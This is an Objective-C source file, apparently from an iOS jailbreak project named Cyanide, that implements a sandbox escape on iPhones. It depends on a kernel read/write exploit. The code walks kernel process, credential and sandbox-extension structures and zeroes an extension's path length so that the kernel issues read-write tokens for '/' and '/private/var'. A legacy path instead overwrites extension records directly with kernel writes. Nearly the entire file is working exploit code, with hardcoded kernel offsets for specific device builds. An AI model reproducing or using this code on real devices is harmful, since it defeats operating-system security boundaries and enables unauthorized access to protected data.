//
//  sandbox.m
//  Cyanide
//
//  Created by seo on 4/6/26.
//

#import <Foundation/Foundation.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/mount.h>
#import <sys/stat.h>

#import "sandbox.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/krw.h"
#import "../kexploit/kutils.h"
#import "../kexploit/vnode.h"
#import "../kexploit/offsets.h"
#import "../kexploit/xpaci.h"
#import "../kexploit/terminus_backend.h"
#import "../kexploit/terminus_duo_selftest.h"
#import "../research/sandbox_research.h"
#import "../kexploit/kexploit_opa334.h"

// Terminus krw_api.m: exact zero store through the sealed zero carrier.
extern int krw_kzero64(uint64_t kaddr);
// Terminus krw_api.m: bulk read session + readiness (used by mtefix21 so the
// sandbox walk runs on the fast bulk route instead of the sealed relay).
extern int krw_kread_bulk_session_begin(void);
extern int krw_kread_bulk_session_end(void);
extern BOOL krw_is_ready(void);
extern NSString *krw_last_error(void);

// ---------------------------------------------------------------------------
// mtefix19: safe /private/var read/write unlock for the iOS 27 Terminus target
// (MIE / 42-bit VA / MTE tags).
//
// The original patch_sandbox_ext() body below walks sandbox_label /
// extension_set with the pre-iOS-27 struct layout and raw kread/kwrite calls.
// On 24A446 that read a tagged pointer whose tag did not match the allocation
// and the kernel took an MTE tag fault inside kread64 (mtefix18 panic:
// far 0xfcfffe349f34baf0 vs allocation tag 0x9). This path is the method
// proven on iPhone18,2 / 24A446 by FilzaJailed27 and lara
// (krw_sandbox_issue_tokens):
//
//   1. issue + consume an ordinary rw extension for our own tmp directory;
//   2. locate that extension record through
//      proc_self -> proc_ro -> ucred -> cr_label -> sandbox -> ext set
//      (9 class buckets; node {next, ext list, class name};
//       ext {next, type@0x36, path@0x40, length@0x48});
//   3. zero ONLY the 8-byte path length with krw_kzero64 (zero-only carrier;
//      the unsigned-max carrier must not touch this small MTE-tagged object);
//   4. while length == 0 the kernel issues rw tokens for "/" and "/private/var";
//   5. release the temporary handle: the kernel unlinks and frees the
//      wide-open record, so nothing patched outlives the call;
//   6. consume the issued tokens -> rw below those paths.
// Every pointer read keeps its MTE tag nibble (xpaci canonicalises the 42-bit
// VA and re-applies the raw tag) and every range is checked before the read
// is issued.
// ---------------------------------------------------------------------------

static const uint64_t kSbxExtSetOffset = 0x10;
static const unsigned kSbxBucketCount = 9;
static const uint64_t kSbxClassListOffset = 0x08;
static const uint64_t kSbxExtTypeOffset = 0x36;
static const uint64_t kSbxExtPathOffset = 0x40;
static const uint64_t kSbxExtLengthOffset = 0x48;
static const unsigned kSbxMaxList = 4096;

static bool sbx_is_kernel_ptr(uint64_t v) {
    if (!v) return false;
    uint64_t norm = v | 0x0f00000000000000ULL;
    return norm >= 0xfffffe0000000000ULL && norm < 0xfffffffffffff000ULL;
}

static bool sbx_read_ptr(uint64_t addr, uint64_t *out) {
    if (!out || !sbx_is_kernel_ptr(addr)) return false;
    uint64_t raw = 0;
    if (terminus_backend_read(addr, &raw, sizeof raw) != 0) return false;
    uint64_t v = xpaci(raw);
    if (!sbx_is_kernel_ptr(v)) return false;
    *out = v;
    return true;
}

// 1 = pointer read, 0 = NULL terminator, -1 = read failed.
static int sbx_read_link(uint64_t addr, uint64_t *out) {
    if (!out || !sbx_is_kernel_ptr(addr)) return -1;
    uint64_t raw = 0;
    if (terminus_backend_read(addr, &raw, sizeof raw) != 0) return -1;
    if (raw == 0) { *out = 0; return 0; }
    uint64_t v = xpaci(raw);
    if (!sbx_is_kernel_ptr(v)) return -1;
    *out = v;
    return 1;
}

static bool sbx_find_extension(uint64_t set, const char *path, uint64_t *extOut) {
    const uint64_t wanted = strlen(path);
    if (wanted == 0 || wanted >= PATH_MAX) return false;
    for (unsigned bucket = 0; bucket < kSbxBucketCount; ++bucket) {
        uint64_t node = 0;
        if (sbx_read_link(set + 8ULL * bucket, &node) < 0) return false;
        for (unsigned n = 0; node && n < kSbxMaxList; ++n) {
            uint64_t ext = 0;
            if (sbx_read_link(node + kSbxClassListOffset, &ext) < 0) return false;
            for (unsigned e = 0; ext && e < kSbxMaxList; ++e) {
                uint8_t type = 0xff;
                uint64_t fields[2] = {0, 0};
                if (terminus_backend_read(ext + kSbxExtTypeOffset, &type, 1) != 0 ||
                    terminus_backend_read(ext + kSbxExtPathOffset, fields, sizeof fields) != 0) {
                    return false;
                }
                if (type == 0 && fields[1] == wanted) {
                    char stored[PATH_MAX];
                    memset(stored, 0, sizeof stored);
                    uint64_t pathPtr = xpaci(fields[0]);
                    if (sbx_is_kernel_ptr(pathPtr) &&
                        terminus_backend_read(pathPtr, stored, (size_t)wanted) == 0 &&
                        memcmp(stored, path, (size_t)wanted) == 0) {
                        *extOut = ext;
                        return true;
                    }
                }
                if (sbx_read_link(ext, &ext) < 0) return false;
            }
            if (sbx_read_link(node, &node) < 0) return false;
        }
    }
    return false;
}

static bool sbx_read_raw(uint64_t addr, void *out, size_t size) {
    if (!out || size == 0 || !sbx_is_kernel_ptr(addr)) return false;
    return terminus_backend_read(addr, out, size) == 0;
}

// mtefix21: XNU proc_pidhash lookup for this process -- the route Duo's
// RCResolveProcByPID and lara's lara_krw_proc_by_pid use: descriptor ->
// table -> bucket -> link -> proc, a handful of kernel reads instead of
// walking allproc. Only enabled for the exact iPhone18,2 / 24A446 profile
// whose descriptor VA is verified (Terminus offsets_24a94425.h, lara
// libkrw.m build table); every other target returns false and the caller
// falls back to proc_self().
static uint32_t sbx_pid_hash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= 0x7feb352dU;
    pid ^= pid >> 15;
    pid *= 0x846ca68bU;
    pid ^= pid >> 16;
    return pid;
}

static bool sbx_resolve_self_proc_pidhash(pid_t wanted, uint64_t *procOut) {
    if (!procOut || wanted <= 0) return false;
    const char *profile = terminus_backend_profile_name();
    if (!profile ||
        (strcmp(profile, "iphone18,2-24A446") != 0 &&
         strcmp(profile, "iphone18,2-24A446-kaslr") != 0)) {
        return false;
    }
    uint64_t slide = terminus_backend_kernel_slide();
    if (!slide) return false;
    uint64_t descriptor = 0;
    if (!sbx_read_raw(0xfffffe000b853618ULL + slide, &descriptor,
                      sizeof descriptor)) {
        return false;
    }
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) return false;
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) return false;
    uint64_t table = descriptor | 0x00ff000000000000ULL;
    uint64_t index = (uint64_t)(sbx_pid_hash((uint32_t)wanted) & (uint32_t)mask);
    if (!sbx_is_kernel_ptr(table) || index > mask) return false;
    uint64_t rawLink = 0;
    if (!sbx_read_raw(table + index * 8ULL, &rawLink, sizeof rawLink))
        return false;
    uint64_t previousLink = 0;
    for (unsigned chain = 0; chain < 24 && rawLink; ++chain) {
        uint64_t link = xpaci(rawLink);
        if (!sbx_is_kernel_ptr(link) || link < 0xa0ULL || link == previousLink)
            break;
        previousLink = link;
        uint64_t proc = link - 0xa0ULL;   // p_pidhashlink
        uint32_t pid = 0;
        if (!sbx_read_raw(proc + off_proc_p_pid, &pid, sizeof pid))
            return false;
        if (pid == (uint32_t)wanted) {
            *procOut = proc;
            return true;
        }
        if (!sbx_read_raw(link, &rawLink, sizeof rawLink)) return false;
    }
    return false;
}

static int sbx_escape_tokens_var_rw(void) {
    if (check_sandbox_var_rw() == 0) return 0;

    // mtefix20: fail closed. This walk reads kernel memory through the Terminus
    // backend (terminus_backend_read -> krw_kreadbuf); without an active
    // Terminus backend there is no validated KRW path here, so refuse instead
    // of issuing reads on a stale or half-initialised primitive.
    if (!terminus_backend_is_active()) {
        printf("[SANDBOX] token escape: Terminus backend not active; refusing (fail closed)\n");
        return -1;
    }

    char resolved[PATH_MAX];
    NSString *temporary = [NSTemporaryDirectory() stringByStandardizingPath];
    const char *own = realpath(temporary.fileSystemRepresentation, resolved);
    if (!own) own = temporary.fileSystemRepresentation;
    size_t ownLength = strlen(own);
    char ownPath[PATH_MAX];
    snprintf(ownPath, sizeof ownPath, "%s", own);
    while (ownLength > 1 && ownPath[ownLength - 1] == '/') {
        ownPath[--ownLength] = 0;
    }

    char *ownToken = sandbox_extension_issue_file("com.apple.app-sandbox.read-write", ownPath, 0);
    int64_t handle = ownToken ? sandbox_extension_consume(ownToken) : -1;
    free(ownToken);
    if (handle < 0) {
        printf("[SANDBOX] token escape: could not consume own tmp extension (errno=%d)\n", errno);
        return -1;
    }

    // mtefix21: the walk below runs on krw_kreadbuf, which only takes the
    // fast bulk route while an ANE bulk read session is open; without one it
    // falls to the sealed per-qword relay, which fails on H18 ("terminus read
    // failed" -> proc_self failed). The app's outer session is closed at the
    // Duo handover and the Duo worker's session is idle-closed whenever
    // Cyanide leaves the foreground (reopened only by a Duo command or the
    // Apply path). Reopen the worker's session when the Duo session is alive;
    // otherwise open one just for this walk and close it afterwards (same
    // pattern as FilzaJailed27 krw_sandbox_issue_tokens).
    BOOL openedBulkHere = NO;
    if (TerminusDuoGeneralSessionActive()) {
        if (!TerminusDuoGeneralSessionIdleBulkOpen()) {
            printf("[SANDBOX] token escape: Duo bulk read session reopen failed; refusing (fail closed)\n");
            sandbox_extension_release(handle);
            return -1;
        }
        printf("[SANDBOX] token escape: Duo bulk read session open\n");
    } else if (krw_is_ready()) {
        int bulkStatus = krw_kread_bulk_session_begin();
        if (bulkStatus == 0) {
            openedBulkHere = YES;
            terminus_backend_bulk_marker_write();
            printf("[SANDBOX] token escape: opened bulk read session\n");
        } else {
            printf("[SANDBOX] token escape: bulk read session begin status=%d (%s)\n",
                   bulkStatus, krw_last_error().UTF8String ?: "unknown");
        }
    }
    // mtefix21: the op-error latch is sticky and process-wide; start clean so
    // a read failure below is attributable to this walk.
    krw_op_error_clear();

    bool ok = false;
    uint64_t proc = 0;
    if (sbx_resolve_self_proc_pidhash(getpid(), &proc)) {
        printf("[SANDBOX] token escape: self proc via PID hash=%#llx\n", proc);
    } else {
        printf("[SANDBOX] token escape: PID hash lookup unavailable; using proc_self()\n");
        proc = proc_self();
    }
    uint64_t ro = 0, backref = 0, cred = 0, label = 0, sandbox = 0, set = 0, ext = 0;
    if (!sbx_is_kernel_ptr(proc)) {
        printf("[SANDBOX] token escape: self proc lookup failed (proc=%#llx)\n", proc);
    } else if (!sbx_read_ptr(proc + off_proc_p_proc_ro, &ro) ||
               !sbx_read_ptr(ro, &backref) ||
               (backref | 0x0f00000000000000ULL) != (proc | 0x0f00000000000000ULL)) {
        printf("[SANDBOX] token escape: proc_ro walk failed (proc=%#llx ro=%#llx backref=%#llx)\n",
               proc, ro, backref);
    } else if (!sbx_read_ptr(ro + off_proc_ro_p_ucred, &cred) ||
               !sbx_read_ptr(cred + off_ucred_cr_label, &label) ||
               !sbx_read_ptr(label + off_label_l_perpolicy_sandbox, &sandbox) ||
               !sbx_read_ptr(sandbox + kSbxExtSetOffset, &set)) {
        printf("[SANDBOX] token escape: cred/label/sandbox walk failed\n");
    } else if (!sbx_find_extension(set, ownPath, &ext)) {
        printf("[SANDBOX] token escape: own tmp extension not found in sandbox set\n");
    } else {
        uint64_t lenAddr = ext + kSbxExtLengthOffset;
        uint64_t check = ~0ULL;
        if (krw_kzero64(lenAddr) != 0 ||
            terminus_backend_read(lenAddr, &check, sizeof check) != 0 || check != 0) {
            printf("[SANDBOX] token escape: length clear failed (readback=%#llx)\n", check);
        } else {
            static const char *const paths[] = { "/", "/private/var" };
            int consumed = 0;
            for (int i = 0; i < 2; i++) {
                char *tok = sandbox_extension_issue_file("com.apple.app-sandbox.read-write",
                                                         paths[i], 0);
                if (!tok) {
                    printf("[SANDBOX] token escape: token for %s refused (errno=%d)\n",
                           paths[i], errno);
                    continue;
                }
                int64_t h = sandbox_extension_consume(tok);
                free(tok);
                if (h >= 0) consumed++;
            }
            ok = (consumed > 0) && (check_sandbox_var_rw() == 0);
            printf("[SANDBOX] token escape: issued+consumed=%d rw=%d\n", consumed, ok);
        }
    }

    int released = sandbox_extension_release(handle);
    printf("[SANDBOX] token escape %s (temp handle released=%d)\n",
           ok ? "ok" : "failed", released == 0);
    if (openedBulkHere) {
        int bulkEnd = krw_kread_bulk_session_end();
        if (bulkEnd == 0) terminus_backend_bulk_marker_clear();
        printf("[SANDBOX] token escape: closed bulk read session (status=%d)\n", bulkEnd);
    }
    return ok ? 0 : -1;
}


// The original idea is from https://x.com/CrazyMind90/status/2040484080622465056
// Kudos to CrazyMind90 for revealing new sbx escape technique!
// This is almost same behavior with sandbox_extension_consume with r/w on root
// Confirmed works on iPhone 14 Pro/17.2.1, iPhone SE3/26.0
int patch_sandbox_ext(void) {
    // mtefix19: on iOS 27 Terminus targets (MIE) the pre-27 raw struct walk
    // below faults on tagged sandbox pointers (mtefix18 panic). Route those
    // devices to the proven token method instead; older iOS keeps the walk.
    if (terminus_backend_target_supported()) {
        return sbx_escape_tokens_var_rw();
    }
    uint64_t label = proc_get_cred_label(proc_self());
    uint64_t sbx = label_get_sandbox(label);
    struct sandbox_label sbx_lbl = {0};
    kreadbuf(sbx, &sbx_lbl, sizeof(struct sandbox_label));
    uint64_t ext_set_kptr = (uint64_t)sbx_lbl.extension_set;
    
    struct extension_set ext_set = {0};
    kreadbuf(ext_set_kptr, &ext_set, sizeof(struct extension_set));
    for(int i = 0; i < 9; i++) {
        uint64_t ext_class_node_kptr = (uint64_t)ext_set.type_buckets[i];
        if(ext_class_node_kptr != 0) {
            struct extension_class_node ext_class_node = {0};
            kreadbuf(ext_class_node_kptr, &ext_class_node, sizeof(ext_class_node));
            
            char name[256] = {0};
            kreadbuf((uint64_t)ext_class_node.class_name, name, 256-1);
            
            if (strstr(name, "com.apple.sandbox.container") == NULL) {
                continue;
            }
            
            uint64_t ext_kptr = (uint64_t)ext_class_node.ext_list_head;
            if (!ext_kptr) continue;
            
            struct extension ext = {0};
            kreadbuf(ext_kptr, &ext, sizeof(ext));
            uint64_t path_buf = (uint64_t)ext.data_ptr;
            
            uint8_t root_path[] = { '/', '\0' };
            kwritebuf(path_buf, root_path, 2);
            
            const char *new_class = "com.apple.app-sandbox.read-write";
            kwritebuf(path_buf + 2, (void *)new_class, strlen(new_class) + 1);
            
            uint8_t cn_buf[0x20];
            kreadbuf(ext_class_node_kptr, cn_buf, 0x20);
            *(uint64_t *)(cn_buf + offsetof(struct extension_class_node, class_name)) = path_buf + 2;
            kwrite_zone_element(ext_class_node_kptr, cn_buf, 0x20);
            
            kwrite64(ext_kptr + offsetof(struct extension, path_len), 1);
            kwrite8(ext_kptr + offsetof(struct extension, file.consumed), 1);
            kwrite8(ext_kptr + offsetof(struct extension, file.storage_class), SC_ISSUED);
            
            struct stat st;
            stat("/", &st);
            kwrite32(ext_kptr + offsetof(struct extension, file.st_dev), (uint32_t)st.st_dev);
            kwrite64(ext_kptr + offsetof(struct extension, st_ino), (uint64_t)st.st_ino);
            
            kwrite64(ext_set_kptr + offsetof(struct extension_set, type_buckets[0]), ext_class_node_kptr);
            
            if(check_sandbox_var_rw() == -1)    return -1;

            return 0;
        }
    }
    
    return -1;
}

int check_sandbox_var_rw(void) {
    pid_t pid = getpid();
    int r = sandbox_check(pid, "file-read-data",  SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT, "/private/var");
    int w = sandbox_check(pid, "file-write-data", SANDBOX_FILTER_PATH | SANDBOX_CHECK_NO_REPORT, "/private/var");
    return (r == 0 && w == 0) ? 0 : -1;
}

// H-06: this used to point the caller's own extension_set type_buckets at the
// donor's extension_class_node objects. Those nodes belong to the donor's
// sandbox label: they are not retained, cloned or reference-counted here, so a
// donor exit (or a concurrent reclaim/replacement of its set) leaves self with
// dangling nodes, and self's own sandbox-label teardown can free nodes it does
// not own. There is no kernel allocator/ownership-transfer primitive in this
// codebase to deep-copy the graph safely.
//
// Fail closed instead of handing out an aliased, donor-lifetime view. The
// self-owned rewrite in patch_sandbox_ext() above is the supported path; the
// old borrow implementation remains in git history for a future, device-
// validated replacement.
int borrow_sandbox_ext(const char* process) {
    printf("[SANDBOX] borrow_sandbox_ext(%s) refused: donor-owned extension "
           "nodes cannot be owned safely (H-06); use patch_sandbox_ext\n",
           process ?: "(null)");
    return -1;
}
